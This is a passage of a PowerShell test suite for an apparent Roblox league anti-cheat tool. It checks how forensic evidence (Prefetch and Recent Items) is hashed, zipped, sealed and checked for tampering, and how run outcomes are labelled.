T executed labels 'the RESULT block names the checks that did not finish' { Set-Collector 'Scan-Tamper' 'Failed' 'boom'; $b = @(Get-ResultBlockLines) -join ' '; $b -match 'RESULT: INCOMPLETE' -and $b -match 'Not finished : .*Scan-Tamper' }
T executed labels 'the RESULT block has no Not finished line when everything finished' { (@(Get-ResultBlockLines) -join ' ') -notmatch 'Not finished' }


# ===================== V12.3.4: speed, silent steps, four evidence zips, result labels =====================
# "executed" = the shipped function ran on this machine with Windows calls stubbed. Real files and real zips are used for the packaging tests.
function New-FakeFolder([string]$root, [int]$count) {
    New-Item -ItemType Directory -Path $root -Force | Out-Null
    New-Item -ItemType Directory -Path (Join-Path $root 'sub') -Force | Out-Null
    $rnd = New-Object System.Random 42
    for ($i = 1; $i -le $count; $i++) {
        $b = New-Object byte[] (200 + $i * 37); $rnd.NextBytes($b)
        $name = $(if ($i % 5 -eq 0) { "sub/F$i.pf" } else { "F$i.lnk" })
        [System.IO.File]::WriteAllBytes((Join-Path $root $name), $b)
    }
}
function New-PackageFixture([string]$name, [bool]$all4 = $true) {
    # builds a package folder the way the script does: two folders packed at the start, two at the end, then zipped and sealed
    $global:EvidenceZips = New-Object System.Collections.ArrayList
    $dir = Join-Path $sandbox $name; New-Item -ItemType Directory $dir -Force | Out-Null
    foreach ($p in 'start\Prefetch', 'start\Recent', 'end\Prefetch', 'end\Recent') { New-FakeFolder (Join-Path $dir ('artifacts\' + $p)) 12 }
    Set-Content (Join-Path $dir '03_system_state.txt') 'state'
    [void](Pack-EvidenceZip $dir 'artifacts\start\Prefetch' '1_PREFETCH_at_START.zip' 'w' 'src1')
    [void](Pack-EvidenceZip $dir 'artifacts\start\Recent' '2_RECENT_ITEMS_at_START.zip' 'w' 'src2')
    if ($all4) {
        [void](Pack-EvidenceZip $dir 'artifacts\end\Prefetch' '3_PREFETCH_at_END.zip' 'w' 'src3')
        [void](Pack-EvidenceZip $dir 'artifacts\end\Recent' '4_RECENT_ITEMS_at_END.zip' 'w' 'src4')
    }
    $zip = Join-Path $sandbox ($name + '.zip')
    Add-FilesToZip $zip $dir (Get-ChildItem $dir -Recurse -File)
    return [PSCustomObject]@{ Dir = $dir; Zip = $zip }
}
function Set-InnerZipEntry([string]$outerZip, [string]$innerName, [scriptblock]$edit) {
    # opens one inner zip held inside the package, lets $edit change it, and puts it back WITHOUT touching the recorded fingerprints
    $z = [System.IO.Compression.ZipFile]::Open($outerZip, 'Update')
    try {
        $e = $z.GetEntry('EVIDENCE_ZIPS/' + $innerName); $ms = New-Object System.IO.MemoryStream; $st = $e.Open(); $st.CopyTo($ms); $st.Dispose(); $e.Delete()
        $ms.Position = 0; $inner = New-Object System.IO.Compression.ZipArchive($ms, [System.IO.Compression.ZipArchiveMode]::Update, $true); & $edit $inner; $inner.Dispose()
        $ne = $z.CreateEntry('EVIDENCE_ZIPS/' + $innerName); $o = $ne.Open(); $ms.Position = 0; $ms.CopyTo($o); $o.Dispose()
    } finally { $z.Dispose() }
}
Add-Type -AssemblyName System.IO.Compression, System.IO.Compression.FileSystem
# the tests below this line up to 'ONE-ZIP LAYOUT' cover the optional four-inner-zip layout (switch on)
$global:EvidenceInnerZips = $true

T executed zips 'each folder becomes one zip that holds every original file with its own hash' {
    $global:EvidenceZips = New-Object System.Collections.ArrayList
    $dir = Join-Path $sandbox 'z1'; New-FakeFolder (Join-Path $dir 'artifacts\start\Prefetch') 20
    $orig = @{}; foreach ($f in Get-ChildItem (Join-Path $dir 'artifacts\start\Prefetch') -Recurse -File) { $orig[($f.FullName.Substring((Join-Path $dir 'artifacts\start\Prefetch').Length).TrimStart('\', '/') -replace '\\', '/')] = (Get-FileHash $f.FullName -Algorithm SHA256).Hash }
    $r = Pack-EvidenceZip $dir 'artifacts\start\Prefetch' '1_PREFETCH_at_START.zip' 'what' 'src'
    $csv = @(Import-Csv (Join-Path $dir 'EVIDENCE_ZIPS\1_PREFETCH_at_START_FILES.csv'))
    $z = [System.IO.Compression.ZipFile]::OpenRead((Join-Path $dir 'EVIDENCE_ZIPS\1_PREFETCH_at_START.zip')); $names = @($z.Entries | ForEach-Object FullName); $z.Dispose()
    $sameHashes = $true; foreach ($row in $csv) { if ($orig[$row.File] -ne $row.Sha256) { $sameHashes = $false } }
    $r.Status -eq 'VERIFIED' -and $r.Files -eq 20 -and $csv.Count -eq 20 -and $names.Count -eq 20 -and $sameHashes -and @($orig.Keys | Where-Object { $names -notcontains $_ }).Count -eq 0 -and -not (Test-Path (Join-Path $dir 'artifacts\start\Prefetch')) }
T executed zips 'a missing source folder is reported, not hidden' {
    $global:EvidenceZips = New-Object System.Collections.ArrayList
    $dir = Join-Path $sandbox 'z2'; New-Item -ItemType Directory $dir -Force | Out-Null
    $r = Pack-EvidenceZip $dir 'artifacts\start\Prefetch' '1_PREFETCH_at_START.zip' 'what' 'src'
    $r.Status -eq 'MISSING' -and $r.Problems.Count -eq 1 -and $global:Collectors.Contains('Package step: evidence zip 1_PREFETCH_at_START.zip') -and $global:Collectors['Package step: evidence zip 1_PREFETCH_at_START.zip'].State -eq 'Failed' -and (Get-EvidenceZipLine) -match 'PROBLEM' }
T executed zips 'an empty folder still gives a valid zip and a list' {
    $global:EvidenceZips = New-Object System.Collections.ArrayList
    $dir = Join-Path $sandbox 'z3'; New-Item -ItemType Directory (Join-Path $dir 'artifacts\start\Recent') -Force | Out-Null
    $r = Pack-EvidenceZip $dir 'artifacts\start\Recent' '2_RECENT_ITEMS_at_START.zip' 'what' 'src'
    $r.Status -eq 'VERIFIED' -and $r.Files -eq 0 -and (Test-Path (Join-Path $dir 'EVIDENCE_ZIPS\2_RECENT_ITEMS_at_START_FILES.csv')) }
T executed zips 'a file that cannot be read is reported and the loose copy is kept' {
    $global:EvidenceZips = New-Object System.Collections.ArrayList
    $dir = Join-Path $sandbox 'z4'; New-FakeFolder (Join-Path $dir 'artifacts\start\Prefetch') 5
    function Get-DirectSha256([string]$p) { if ($p -like '*F3.lnk') { return 'UNREADABLE' }; return (Get-FileHash -LiteralPath $p -Algorithm SHA256).Hash }
    $r = Pack-EvidenceZip $dir 'artifacts\start\Prefetch' '1_PREFETCH_at_START.zip' 'what' 'src'
    $r.Status -eq 'PROBLEMS' -and $r.LooseKept -and (Test-Path (Join-Path $dir 'artifacts\start\Prefetch\F3.lnk')) -and ($r.Problems -join ' ') -match 'F3.lnk' }
T executed zips 'a clean package passes the check: 4 of 4 zips, every file present and matching' {
    $pk = New-PackageFixture 'p1'
    $res = Test-EvidenceZipsInPackage $pk.Zip
    $res.Problems -eq 0 -and @($res.Lines | Where-Object { $_ -like '[[]OK]*' }).Count -eq 4 -and (Get-EvidenceZipLine) -match '^4 of 4 packed and verified' }
T executed zips 'a missing inner zip is reported' {
    $pk = New-PackageFixture 'p2'
    $z = [System.IO.Compression.ZipFile]::Open($pk.Zip, 'Update'); $z.GetEntry('EVIDENCE_ZIPS/3_PREFETCH_at_END.zip').Delete(); $z.Dispose()
    $res = Test-EvidenceZipsInPackage $pk.Zip
    $res.Problems -eq 1 -and ($res.Lines -join ' ') -match '3_PREFETCH_at_END.zip: MISSING' }
T executed zips 'a missing file list is reported' {
    $pk = New-PackageFixture 'p3'
    $z = [System.IO.Compression.ZipFile]::Open($pk.Zip, 'Update'); $z.GetEntry('EVIDENCE_ZIPS/2_RECENT_ITEMS_at_START_FILES.csv').Delete(); $z.Dispose()
    $res = Test-EvidenceZipsInPackage $pk.Zip
    $res.Problems -eq 1 -and ($res.Lines -join ' ') -match 'file list .* MISSING' }
T executed zips 'a file removed from inside an evidence zip is reported by name' {
    $pk = New-PackageFixture 'p4'
    Set-InnerZipEntry $pk.Zip '1_PREFETCH_at_START.zip' { param($inner) $inner.GetEntry('F2.lnk').Delete() }
    $res = Test-EvidenceZipsInPackage $pk.Zip; $t = $res.Lines -join ' '
    $res.Problems -ge 1 -and $t -match '1_PREFETCH_at_START.zip' -and $t -match 'missing: F2.lnk' }
T executed zips 'a file changed inside an evidence zip is reported as damaged' {
    $pk = New-PackageFixture 'p5'
    Set-InnerZipEntry $pk.Zip '4_RECENT_ITEMS_at_END.zip' { param($inner) $e = $inner.GetEntry('F1.lnk'); $e.Delete(); $n = $inner.CreateEntry('F1.lnk'); $o = $n.Open(); $o.WriteByte(7); $o.Dispose() }
    $res = Test-EvidenceZipsInPackage $pk.Zip; $t = $res.Lines -join ' '
    $res.Problems -ge 1 -and $t -match 'damaged: F1.lnk' }
T executed zips 'an inner zip that is not a zip any more is reported as damaged' {
    $pk = New-PackageFixture 'p6'
    $z = [System.IO.Compression.ZipFile]::Open($pk.Zip, 'Update'); $z.GetEntry('EVIDENCE_ZIPS/2_RECENT_ITEMS_at_START.zip').Delete(); $e = $z.CreateEntry('EVIDENCE_ZIPS/2_RECENT_ITEMS_at_START.zip'); $o = $e.Open(); $b = [byte[]](1..200); $o.Write($b, 0, $b.Length); $o.Dispose(); $z.Dispose()
    $res = Test-EvidenceZipsInPackage $pk.Zip; $t = $res.Lines -join ' '
    $res.Problems -ge 1 -and $t -match 'DAMAGED' }
T executed zips 'an extra file slipped into an evidence zip is reported' {
    $pk = New-PackageFixture 'p7'
    Set-InnerZipEntry $pk.Zip '3_PREFETCH_at_END.zip' { param($inner) $n = $inner.CreateEntry('PLANTED.pf'); $o = $n.Open(); $o.WriteByte(1); $o.Dispose() }
    $res = Test-EvidenceZipsInPackage $pk.Zip
    $res.Problems -ge 1 -and ($res.Lines -join ' ') -match 'not listed: PLANTED.pf' }
T executed zips 'a package with only 2 of the 4 zips fails the check and the summary line says so' {
    $pk = New-PackageFixture 'p8' $false
    $res = Test-EvidenceZipsInPackage $pk.Zip
    $res.Problems -eq 2 -and (Get-EvidenceZipLine) -match '2 of 4' -and (Get-EvidenceZipLine) -match '2 not created' }
T executed zips 'the written zip report says what is in each zip and lists a problem when there is one' {
    $pk = New-PackageFixture 'p9' $false
    $w = Join-Path $sandbox 'p9rep'; New-Item -ItemType Directory $w -Force | Out-Null
    Build-EvidenceZipsText $w; $t = (Get-Content (Join-Path $w '00_EVIDENCE_ZIPS.txt')) -join "`n"
    $t -match '1_PREFETCH_at_START.zip' -and $t -match 'Files      : 12' -and $t -match '3_PREFETCH_at_END.zip\s+NOT CREATED' -and $t -match 'Get-FileHash' }
T executed zips 'a failed zip makes the final outcome INCOMPLETE, never COMPLIANT' {
    $global:EvidenceZips = New-Object System.Collections.ArrayList
    $dir = Join-Path $sandbox 'z5'; New-Item -ItemType Directory $dir -Force | Out-Null
    [void](Pack-EvidenceZip $dir 'artifacts\start\Prefetch' '1_PREFETCH_at_START.zip' 'what' 'src')
    (Outcome) -eq 'INCOMPLETE' }
T executed zips 'simulated whole package: seal, then post-seal check passes for a clean package' {
    $pk = New-PackageFixture 'p10'
    $eh = Get-ZipEntryHashes $pk.Zip
    $man = [ordered]@{ Files = @(); ZipEntriesAtManifestTime = @($eh.Keys | ForEach-Object { [PSCustomObject]@{ Entry = $_; Sha256AtManifestTime = $eh[$_] } }) }
    $tmp = Join-Path $sandbox 'p10man.json'; ($man | ConvertTo-Json -Depth 5) | Set-Content $tmp
    Add-FilesToZip $pk.Zip $sandbox @((Get-Item $tmp)); $z = [System.IO.Compression.ZipFile]::Open($pk.Zip, 'Update'); $z.GetEntry('p10man.json').Delete(); $e = $z.CreateEntry('00_MANIFEST.json'); $o = New-Object System.IO.StreamWriter($e.Open()); $o.Write((Get-Content $tmp -Raw)); $o.Dispose(); $z.Dispose()
    # the manifest must also list itself as absent from ZipEntries; rebuild it from the real entries now
    $eh = Get-ZipEntryHashes $pk.Zip
    $man = [ordered]@{ Files = @(); ZipEntriesAtManifestTime = @($eh.Keys | Where-Object { $_ -ne '00_MANIFEST.json' } | ForEach-Object { [PSCustomObject]@{ Entry = $_; Sha256AtManifestTime = $eh[$_] } }) }
    $z = [System.IO.Compression.ZipFile]::Open($pk.Zip, 'Update'); $z.GetEntry('00_MANIFEST.json').Delete(); $e = $z.CreateEntry('00_MANIFEST.json'); $o = New-Object System.IO.StreamWriter($e.Open()); $o.Write(($man | ConvertTo-Json -Depth 5)); $o.Dispose(); $z.Dispose()
    [void](New-ZipSeal $pk.Zip 'SEAL.txt' 'SEAL')
    $out = Join-Path $sandbox 'p10out'; New-Item -ItemType Directory $out -Force | Out-Null
    Invoke-PostSealCheck $pk.Zip $out 'T'
    $t = (Get-Content (Join-Path $out 'QUALITY-CHECK-T.txt')) -join "`n"
    $t -match 'Result: 0 problem' -and $t -match '\[OK\] 1_PREFETCH' -and $t -match '\[OK\] 3_PREFETCH_at_END.zip: 12 file' }
T executed zips 'simulated whole package: a damaged evidence zip is caught by the post-seal check and named in the report' {
    $pk = New-PackageFixture 'p11'
    $eh = Get-ZipEntryHashes $pk.Zip
    $man = [ordered]@{ Files = @(); ZipEntriesAtManifestTime = @($eh.Keys | ForEach-Object { [PSCustomObject]@{ Entry = $_; Sha256AtManifestTime = $eh[$_] } }) }
    $z = [System.IO.Compression.ZipFile]::Open($pk.Zip, 'Update'); $e = $z.CreateEntry('00_MANIFEST.json'); $o = New-Object System.IO.StreamWriter($e.Open()); $o.Write(($man | ConvertTo-Json -Depth 5)); $o.Dispose(); $z.Dispose()
    [void](New-ZipSeal $pk.Zip 'SEAL.txt' 'SEAL')
    Set-InnerZipEntry $pk.Zip '2_RECENT_ITEMS_at_START.zip' { param($inner) $inner.GetEntry('F4.lnk').Delete() }
    $out = Join-Path $sandbox 'p11out'; New-Item -ItemType Directory $out -Force | Out-Null
    Invoke-PostSealCheck $pk.Zip $out 'T'
    $t = (Get-Content (Join-Path $out 'QUALITY-CHECK-T.txt')) -join "`n"
    $t -notmatch 'Result: 0 problem' -and $t -match '2_RECENT_ITEMS_at_START.zip' -and $t -match 'SEAL.txt' }
T executed zips 'the upload zip is checked against the sealed zip' {
    $pk = New-PackageFixture 'p12'
    $global:FindingsZip = $pk.Zip; $global:ZipHash = (Get-FileHash $pk.Zip -Algorithm SHA256).Hash
    $src = Join-Path $sandbox 'p12src'; New-Item -ItemType Directory $src -Force | Out-Null; Copy-Item $pk.Zip $src; Set-Content (Join-Path $src 'flags.txt') 'x'
    $global:SessionStart = $null
    New-Item -ItemType Directory (Join-Path $sandbox 'p12up') -Force | Out-Null; $up = New-UploadZip $src (Join-Path $sandbox 'p12up')
    $ok = (Test-UploadZipContents $up) -like 'OK*'
    $global:ZipHash = 'AAAA'; $bad = (Test-UploadZipContents $up) -like 'PROBLEM*'
    $ok -and $bad -and ($global:TestCustody -join ' ') -match 'Upload zip check :: OK' }
T executed zips 'the upload zip does not recompress the already compressed evidence' {
    $pk = New-PackageFixture 'p13'
    $a = (Get-Item $pk.Zip).Length; $b = (Get-ChildItem (Join-Path $pk.Dir 'EVIDENCE_ZIPS') -Filter *.zip | Measure-Object Length -Sum).Sum
    # "not recompressed" = the entry is not smaller than the file. PowerShell 7 stores it byte for byte; Windows PowerShell 5.1
    # (.NET Framework) wraps the same bytes in "stored" blocks, which adds 5 bytes per 64 KB block and never makes it smaller.
    $z = [System.IO.Compression.ZipFile]::OpenRead($pk.Zip)
    $inner = @($z.Entries | Where-Object { $_.FullName -like '*.zip' })
    $stored = @($inner | Where-Object { $_.CompressedLength -lt $_.Length -or $_.CompressedLength -gt ($_.Length + 5 * ([math]::Ceiling($_.Length / 65535) + 1) + 16) }).Count; $z.Dispose()
    $inner.Count -gt 0 -and $stored -eq 0 }
T static zips 'both start and end collection pack all four folders, in the same order the names list them' { $m = [regex]::Matches($source, 'Pack-EvidenceZip \$dir ''artifacts\\(start|end)\\(Prefetch|Recent)'' ''(\d_[A-Za-z_]+\.zip)'''); (($m | ForEach-Object { $_.Groups[3].Value }) -join ',') -eq ((Get-EvidenceZipNames) -join ',') -and $m.Count -eq 4 }

# ===================== ONE-ZIP LAYOUT (the default): evidence files stay loose inside the single package zip =====================
$global:EvidenceInnerZips = $false
function New-SealedPackage([string]$name, [bool]$all4 = $true) {
    # same steps as the script: build, zip, manifest of every entry, seal
    $pk = New-PackageFixture $name $all4
    $eh = Get-ZipEntryHashes $pk.Zip
    $man = [ordered]@{ Files = @(); ZipEntriesAtManifestTime = @($eh.Keys | ForEach-Object { [PSCustomObject]@{ Entry = $_; Sha256AtManifestTime = $eh[$_] } }) }
    $z = [System.IO.Compression.ZipFile]::Open($pk.Zip, 'Update'); $e = $z.CreateEntry('00_MANIFEST.json'); $o = New-Object System.IO.StreamWriter($e.Open()); $o.Write(($man | ConvertTo-Json -Depth 5)); $o.Dispose(); $z.Dispose()
    [void](New-ZipSeal $pk.Zip 'SEAL.txt' 'SEAL')
    return $pk
}
function Edit-PackageEntry([string]$zip, [string]$entry, [scriptblock]$edit) {
    # changes the package AFTER sealing, as a person tampering with it would; $edit gets the open archive
    $z = [System.IO.Compression.ZipFile]::Open($zip, 'Update'); try { & $edit $z } finally { $z.Dispose() }
}
T executed onezip 'the default layout is one zip: no inner zips are made, the loose files stay, and each file is listed with its hash' {
    $global:EvidenceZips = New-Object System.Collections.ArrayList
    $dir = Join-Path $sandbox 'o1'; New-FakeFolder (Join-Path $dir 'artifacts\start\Prefetch') 20
    $r = Pack-EvidenceZip $dir 'artifacts\start\Prefetch' '1_PREFETCH_at_START.zip' 'what' 'src'
    $csv = @(Import-Csv (Join-Path $dir 'EVIDENCE_FILE_LISTS\1_PREFETCH_at_START_FILES.csv'))
    $okHash = $true; foreach ($c in $csv) { if ((Get-FileHash (Join-Path $dir ('artifacts\start\Prefetch\' + ($c.File -replace '/', '\'))) -Algorithm SHA256).Hash -ne $c.Sha256) { $okHash = $false } }
    $r.Status -eq 'LISTED' -and $r.Files -eq 20 -and $csv.Count -eq 20 -and $okHash -and -not (Test-Path (Join-Path $dir 'EVIDENCE_ZIPS')) -and @(Get-ChildItem (Join-Path $dir 'artifacts\start\Prefetch') -Recurse -File).Count -eq 20 -and $csv[0].PackagePath -like 'artifacts/start/Prefetch/*' }
T executed onezip 'a folder that was not copied is MISSING, makes the collector Failed and is never called listed' {
    $global:EvidenceZips = New-Object System.Collections.ArrayList
    $dir = Join-Path $sandbox 'o2'; New-Item -ItemType Directory $dir -Force | Out-Null
    $r = Pack-EvidenceZip $dir 'artifacts\start\Prefetch' '1_PREFETCH_at_START.zip' 'what' 'src'
    $r.Status -eq 'MISSING' -and $r.Problems.Count -eq 1 -and $global:Collectors.Contains('Package step: evidence files 1_PREFETCH_at_START') -and $global:Collectors['Package step: evidence files 1_PREFETCH_at_START'].State -eq 'Failed' }
T executed onezip 'an empty folder is listed with 0 files, not treated as a failure' {
    $global:EvidenceZips = New-Object System.Collections.ArrayList
    $dir = Join-Path $sandbox 'o3'; New-Item -ItemType Directory (Join-Path $dir 'artifacts\start\Recent') -Force | Out-Null
    $r = Pack-EvidenceZip $dir 'artifacts\start\Recent' '2_RECENT_ITEMS_at_START.zip' 'what' 'src'
    $r.Status -eq 'LISTED' -and $r.Files -eq 0 }
T executed onezip 'a clean package passes: all four folders found, matching, reported as [OK]' {
    $pk = New-PackageFixture 'o4'
    $res = Test-EvidenceZipsInPackage $pk.Zip
    $res.Problems -eq 0 -and @($res.Lines | Where-Object { $_ -like '[[]OK]*' }).Count -eq 4 -and (Get-EvidenceZipLine) -match '^4 of 4 evidence folders copied and fingerprinted' }
T executed onezip 'passing in the entry hashes already taken gives the same answer (nothing is read twice)' {
    $pk = New-PackageFixture 'o5'; $eh = Get-ZipEntryHashes $pk.Zip
    $a = Test-EvidenceZipsInPackage $pk.Zip $eh; $b = Test-EvidenceZipsInPackage $pk.Zip
    $a.Problems -eq 0 -and $b.Problems -eq 0 -and (@($a.Lines) -join '|') -eq (@($b.Lines) -join '|') }
T executed onezip 'a file removed from the package is reported by name' {
    $pk = New-PackageFixture 'o6'
    Edit-PackageEntry $pk.Zip 'artifacts/start/Prefetch/F2.lnk' { param($z) $z.GetEntry('artifacts/start/Prefetch/F2.lnk').Delete() }
    $res = Test-EvidenceZipsInPackage $pk.Zip; $t = $res.Lines -join ' '
    $res.Problems -eq 1 -and $t -match '1_PREFETCH_at_START' -and $t -match 'missing: F2.lnk' -and $t -match '1 file\(s\) missing' }
T executed onezip 'a file changed inside the package is reported as damaged by name' {
    $pk = New-PackageFixture 'o7'
    Edit-PackageEntry $pk.Zip 'x' { param($z) $e = $z.GetEntry('artifacts/end/Recent/F1.lnk'); $e.Delete(); $n = $z.CreateEntry('artifacts/end/Recent/F1.lnk'); $o = $n.Open(); $o.WriteByte(7); $o.Dispose() }
    $res = Test-EvidenceZipsInPackage $pk.Zip; $t = $res.Lines -join ' '
    $res.Problems -eq 1 -and $t -match '4_RECENT_ITEMS_at_END' -and $t -match 'damaged: F1.lnk' }
T executed onezip 'an extra file planted among the evidence is reported as not listed' {
    $pk = New-PackageFixture 'o8'
    Edit-PackageEntry $pk.Zip 'x' { param($z) $n = $z.CreateEntry('artifacts/end/Prefetch/PLANTED.pf'); $o = $n.Open(); $o.WriteByte(1); $o.Dispose() }
    $res = Test-EvidenceZipsInPackage $pk.Zip; $t = $res.Lines -join ' '
    $res.Problems -eq 1 -and $t -match '3_PREFETCH_at_END' -and $t -match 'not listed: PLANTED.pf' }
T executed onezip 'a missing file list is reported' {
    $pk = New-PackageFixture 'o9'
    Edit-PackageEntry $pk.Zip 'x' { param($z) $z.GetEntry('EVIDENCE_FILE_LISTS/2_RECENT_ITEMS_at_START_FILES.csv').Delete() }
    $res = Test-EvidenceZipsInPackage $pk.Zip
    $res.Problems -eq 1 -and ($res.Lines -join ' ') -match '2_RECENT_ITEMS_at_START: its file list .* is MISSING' }
T executed onezip 'a folder that was never copied is reported and the line says how many are missing' {
    $pk = New-PackageFixture 'o10' $false
    $res = Test-EvidenceZipsInPackage $pk.Zip; $l = Get-EvidenceZipLine
    $res.Problems -eq 2 -and $l -match '^2 of 4' -and $l -match '2 not created' -and ($res.Lines -join ' ') -match '3_PREFETCH_at_END: this evidence folder was never copied' }
T executed onezip 'a folder listed with problems is reported and is never counted as fine' {
    $global:EvidenceZips = New-Object System.Collections.ArrayList
    $dir = Join-Path $sandbox 'o11'; New-FakeFolder (Join-Path $dir 'artifacts\start\Prefetch') 5
    $r = Pack-EvidenceZip $dir 'artifacts\start\Prefetch' '1_PREFETCH_at_START.zip' 'what' 'src'
    $r.Status = 'PROBLEMS'; $r.Problems = @('F9.pf: could not be read, so it has no fingerprint')
    $zip = Join-Path $sandbox 'o11.zip'; Add-FilesToZip $zip $dir (Get-ChildItem $dir -Recurse -File)
    $res = Test-EvidenceZipsInPackage $zip; $t = $res.Lines -join ' '
    $res.Problems -ge 1 -and $t -match 'was not listed cleanly \(PROBLEMS\)' -and (Get-EvidenceZipLine) -match 'PROBLEM: 1_PREFETCH_at_START \(PROBLEMS\)' }
T executed onezip 'an unlisted folder makes the final outcome INCOMPLETE, never COMPLIANT' {
    $global:EvidenceZips = New-Object System.Collections.ArrayList
    $dir = Join-Path $sandbox 'o12'; New-Item -ItemType Directory $dir -Force | Out-Null
    [void](Pack-EvidenceZip $dir 'artifacts\start\Prefetch' '1_PREFETCH_at_START.zip' 'what' 'src')
    (Outcome) -eq 'INCOMPLETE' }
T executed onezip '00_EVIDENCE_FILES.txt says what each folder is, where it is in the zip, and shows the one not copied' {
    $pk = New-PackageFixture 'o13' $false
    $w = Join-Path $sandbox 'o13rep'; New-Item -ItemType Directory $w -Force | Out-Null
    Build-EvidenceZipsText $w; $t = (Get-Content (Join-Path $w '00_EVIDENCE_FILES.txt')) -join "`n"
    $t -match '1_PREFETCH_at_START' -and $t -match 'Files\s+: 12' -and $t -match 'In the zip at: artifacts/start/Prefetch/' -and $t -match '3_PREFETCH_at_END\s+NOT CREATED' -and $t -match 'Get-FileHash' -and -not (Test-Path (Join-Path $w '00_EVIDENCE_ZIPS.txt')) }
T executed onezip 'whole package: seal + post-seal check passes for a clean one-zip package' {
    $pk = New-SealedPackage 'o14'
    $out = Join-Path $sandbox 'o14out'; New-Item -ItemType Directory $out -Force | Out-Null
    Invoke-PostSealCheck $pk.Zip $out 'T'
    $t = (Get-Content (Join-Path $out 'QUALITY-CHECK-T.txt')) -join "`n"
    $t -match 'Result: 0 problem' -and $t -match '\[OK\] 3_PREFETCH_at_END: 12 file' -and $t -match '\[OK\] 1_PREFETCH_at_START: 12 file' }
T executed onezip 'whole package: a file changed after sealing is caught by BOTH the seal and the evidence check, and named' {
    $pk = New-SealedPackage 'o15'
    Edit-PackageEntry $pk.Zip 'x' { param($z) $z.GetEntry('artifacts/start/Recent/F4.lnk').Delete(); $n = $z.CreateEntry('artifacts/start/Recent/F4.lnk'); $o = $n.Open(); $o.WriteByte(9); $o.Dispose() }
    $out = Join-Path $sandbox 'o15out'; New-Item -ItemType Directory $out -Force | Out-Null
    Invoke-PostSealCheck $pk.Zip $out 'T'
    $t = (Get-Content (Join-Path $out 'QUALITY-CHECK-T.txt')) -join "`n"
    $t -notmatch 'Result: 0 problem' -and $t -match 'damaged: F4.lnk' -and $t -match 'SEAL.txt' }
T executed onezip 'whole package: a file deleted after sealing is caught and named' {
    $pk = New-SealedPackage 'o16'
    Edit-PackageEntry $pk.Zip 'x' { param($z) $z.GetEntry('artifacts/end/Prefetch/F3.lnk').Delete() }
    $out = Join-Path $sandbox 'o16out'; New-Item -ItemType Directory $out -Force | Out-Null
    Invoke-PostSealCheck $pk.Zip $out 'T'
    $t = (Get-Content (Join-Path $out 'QUALITY-CHECK-T.txt')) -join "`n"
    $t -notmatch 'Result: 0 problem' -and $t -match 'missing: F3.lnk' }
T executed onezip 'whole package: a damaged (unreadable) package zip is reported, not silently passed' {
    $pk = New-SealedPackage 'o17'
    $bytes = [System.IO.File]::ReadAllBytes($pk.Zip); for ($i = 100; $i -lt 140; $i++) { $bytes[$i] = 0 }
    [System.IO.File]::WriteAllBytes($pk.Zip, $bytes)
    $out = Join-Path $sandbox 'o17out'; New-Item -ItemType Directory $out -Force | Out-Null
    $threw = $false; try { Invoke-PostSealCheck $pk.Zip $out 'T' } catch { $threw = $true }
    $q = Join-Path $out 'QUALITY-CHECK-T.txt'; $t = ''; if (Test-Path $q) { $t = (Get-Content $q) -join "`n" }
    (Test-Path $q) -and $t -notmatch 'Result: 0 problem' }
T executed onezip 'the how-to-verify line describes the layout in use' {
    $one = Get-EvidenceHowToLine; $global:EvidenceInnerZips = $true; $four = Get-EvidenceHowToLine; $global:EvidenceInnerZips = $false
    $one -match 'EVIDENCE_FILE_LISTS' -and $one -notmatch 'four zips' -and $four -match 'four zips' }
T executed onezip 'the report label follows the layout' { $a = Get-EvidenceLabel; $global:EvidenceInnerZips = $true; $b = Get-EvidenceLabel; $global:EvidenceInnerZips = $false; $a -eq 'Evidence files' -and $b -eq 'Evidence zips' }
T static onezip 'the shipped default is the one-zip layout' { $source -match '(?m)^\$global:EvidenceInnerZips = \$false' }
T static onezip 'the how-to-verify text, report labels and post-seal check use the layout-aware helpers' { $source -match 'Get-EvidenceHowToLine\)' -and $source -match 'Get-EvidenceLabel' -and $source -match 'Test-EvidenceZipsInPackage \$zipPath \$eh' }
$global:EvidenceInnerZips = $true   # the earlier four-zip tests below and the benchmarks run in the optional layout

# ---- result labels ----
T executed result 'the five old outcomes map to the four labels' { (Get-OutcomeLabel 'CLEAN') -eq 'COMPLIANT' -and (Get-OutcomeLabel 'SUSPICIOUS') -eq 'REVIEW REQUIRED' -and (Get-OutcomeLabel 'CHEATS FLAGGED') -eq 'REVIEW REQUIRED' -and (Get-OutcomeLabel 'RULE BROKEN') -eq 'REVIEW REQUIRED' -and (Get-OutcomeLabel 'INCOMPLETE') -eq 'INCOMPLETE' -and (Get-OutcomeLabel 'INVALID') -eq 'INVALID' }
T executed result 'a clean run reads COMPLIANT with a reason and the check counts' { $b = @(Get-ResultBlockLines) -join "`n"; $b -match 'RESULT: COMPLIANT' -and $b -match 'Checks\s+: 0 passed, 0 failed, 0 skipped, 0 unfinished' }
T executed result 'passed, failed, skipped and unfinished checks are counted separately' {
    Set-Collector 'A' 'Completed' ''; Set-Collector 'B' 'Completed' ''; Set-Collector 'Scan-Tamper' 'Failed' 'boom'; Set-Collector 'C' 'Skipped' 'x'; Set-Collector 'D' 'Partially Completed' 'x'; Set-Collector 'E' 'Unavailable' 'x'
    (Get-CheckCountsLine) -match '^2 passed, 1 failed, 1 skipped, 2 unfinished' }
T executed result 'postponed checks that never ran count as unfinished' { [void]$global:DeferredScanSteps.Add('Scan-RobloxMemory'); (Get-CheckCountsLine) -match '1 unfinished' }
T executed result 'INVALID: Roblox closed at DONE gives INVALID with the reason, even next to other findings' {
    Add-InvalidReason 'Roblox was not open when the player typed DONE'; Add-Finding 'RULE' 'Display' 'two displays' 'd'
    $r = Get-CurrentFinalOutcome; $b = @(Get-ResultBlockLines) -join "`n"; $f = @(Get-FinalOutcomeLines) -join "`n"
    $r.Outcome -eq 'INVALID' -and $b -match 'RESULT: INVALID' -and $b -match 'Why\s+: Roblox was not open' -and $f -match 'does not count' -and $f -match 'Roblox was not open' -and (Get-OutcomeStaffAction 'INVALID') -match 'run it again' }
T executed result 'INVALID: a run flagged for restart is INVALID even without a stated reason' { $global:RunMustRestart = $true; (Outcome) -eq 'INVALID' }
T executed result 'REVIEW REQUIRED keeps the detail words so staff still see why' {
    Add-Finding 'RULE' 'Display' 'two displays' 'd'; (@(Get-ResultBlockLines) -join "`n") -match 'RESULT: REVIEW REQUIRED \(a league rule was broken\)' }
T executed result 'INCOMPLETE names what did not finish' { Set-Collector 'Scan-Tamper' 'Failed' 'boom'; $b = @(Get-ResultBlockLines) -join "`n"; $b -match 'RESULT: INCOMPLETE' -and $b -match 'Not finished : .*Scan-Tamper' -and $b -match '1 failed' }
